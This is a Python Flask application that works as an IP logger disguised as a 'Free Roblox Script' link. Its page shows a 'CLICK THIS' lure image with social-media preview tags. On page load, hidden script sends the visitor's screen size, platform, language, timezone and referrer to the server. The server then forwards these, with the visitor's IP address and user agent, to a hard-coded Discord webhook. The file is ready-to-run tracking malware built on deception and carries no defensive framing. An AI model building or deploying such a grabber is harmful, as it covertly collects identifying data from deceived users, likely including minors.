from flask import Flask, request, Response
import requests, datetime, os, io
from PIL import Image, ImageDraw, ImageFont

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"
BASE = "https://tibbs.onrender.com"

def make_image():
    W, H = 600, 400
    img = Image.new("RGB", (W, H), (12, 12, 18))
    d = ImageDraw.Draw(img)
    for y in range(H):
        c = int(30 * (1 - y / H))
        d.line([(0, y), (W, y)], fill=(12 + c, 12 + c, 24 + c))
    # neon box
    d.rectangle([30, 30, W-30, H-30], outline=(57, 255, 20), width=4)
    try:
        f1 = ImageFont.truetype("DejaVuSans-Bold.ttf", 72)
        f2 = ImageFont.truetype("DejaVuSans.ttf", 28)
    except Exception:
        f1 = ImageFont.load_default()
        f2 = ImageFont.load_default()
    d.text((W//2, H//2 - 40), "CLICK THIS", fill=(255, 255, 255), font=f1, anchor="mm")
    d.text((W//2, H//2 + 40), "new roblox script", fill=(57, 255, 20), font=f2, anchor="mm")
    # arrow
    d.line([(W-150, H-110), (W-75, H-60)], fill=(255, 220, 40), width=8)
    d.polygon([(W-75, H-60), (W-110, H-66), (W-90, H-102)], fill=(255, 220, 40))
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    return buf.getvalue()

IMG_BYTES = make_image()

PAGE = f"""<!doctype html><html><head><meta charset="utf-8"><title>Roblox</title>
<meta property="og:title" content="Free Roblox Script">
<meta property="og:description" content="Click to get it">
<meta property="og:image" content="{BASE}/img.png">
<meta property="og:image:width" content="600">
<meta property="og:image:height" content="400">
<meta property="og:type" content="website">
<meta name="twitter:card" content="summary_large_image">
<style>body{{margin:0;height:100vh;display:grid;place-items:center;background:#0b0b0f}}
img{{max-width:90vw;max-height:90vh;border-radius:12px}}</style></head>
<body><img src="/img.png"><script>
fetch('/hit',{{method:'POST',headers:{{'Content-Type':'application/json'}},
body:JSON.stringify({{screen:screen.width+'x'+screen.height,platform:navigator.platform,
lang:navigator.language,tz:Intl.DateTimeFormat().resolvedOptions().timeZone,ref:document.referrer}})}}).catch(()=>{{}});
</script></body></html>"""

@app.route("/")
def index():
    return PAGE

@app.route("/img.png")
def img():
    return Response(IMG_BYTES, mimetype="image/png")

@app.route("/hit", methods=["POST"])
def hit():
    d = request.get_json(silent=True) or {}
    ip = request.headers.get("X-Forwarded-For", request.remote_addr) or "?"
    ua = request.headers.get("User-Agent", "?")
    requests.post(WEBHOOK, json={"embeds": [{
        "title": "Image clicked / logged",
        "color": 0xFF3366,
        "fields": [
            {"name": "IP", "value": ip, "inline": True},
            {"name": "Screen", "value": str(d.get("screen", "?")), "inline": True},
            {"name": "Platform", "value": str(d.get("platform", "?")), "inline": True},
            {"name": "Timezone", "value": str(d.get("tz", "?")), "inline": True},
            {"name": "Language", "value": str(d.get("lang", "?")), "inline": True},
            {"name": "User-Agent", "value": ua[:900], "inline": False},
        ],
        "timestamp": datetime.datetime.utcnow().isoformat() + "Z",
    }]}, timeout=5)
    return ("", 204)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
